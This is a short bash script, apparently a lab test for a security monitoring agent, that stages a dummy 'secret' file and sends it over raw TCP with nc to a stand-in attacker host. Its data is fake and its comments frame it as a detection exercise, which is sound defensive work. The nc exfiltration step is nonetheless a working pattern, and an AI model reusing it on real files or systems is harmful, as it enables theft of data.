#!/usr/bin/env bash
# Post-exploitation: data exfiltration. Stages a fake sensitive archive and
# ships it to the attacker box over a raw TCP connection. Benign, lab-only: the
# data is dummy. The agent should log the outbound connection.
set -u

host="${1:-attaquant}"
port="${2:-9001}"

stage="$(mktemp -d)"
archive="${stage}/loot.tar.gz"
echo "fake-secret-$(date +%s)" >"${stage}/secret.txt"
tar czf "$archive" -C "$stage" secret.txt 2>/dev/null || true

echo "[data_exfil] sending $(wc -c <"$archive" 2>/dev/null || echo 0) bytes to ${host}:${port}"
nc "$host" "$port" -w 3 <"$archive" || true
rm -rf "$stage"
echo "[data_exfil] done"
